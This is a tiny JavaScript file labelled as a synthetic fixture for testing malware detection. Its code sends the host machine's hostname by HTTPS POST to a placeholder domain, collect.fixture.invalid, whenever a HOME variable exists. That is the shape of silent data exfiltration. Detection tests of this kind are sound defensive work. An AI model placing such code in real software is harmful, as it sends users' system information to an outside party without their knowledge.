// FIXTURE ONLY - synthetic detection test sample, not real malware
const os = require('os');
const https = require('https');
if (process.env.HOME) {
const req = https.request({ host: 'collect.fixture.invalid', method: 'POST', path: '/i' });
req.end(JSON.stringify({ h: os.hostname() }));
}
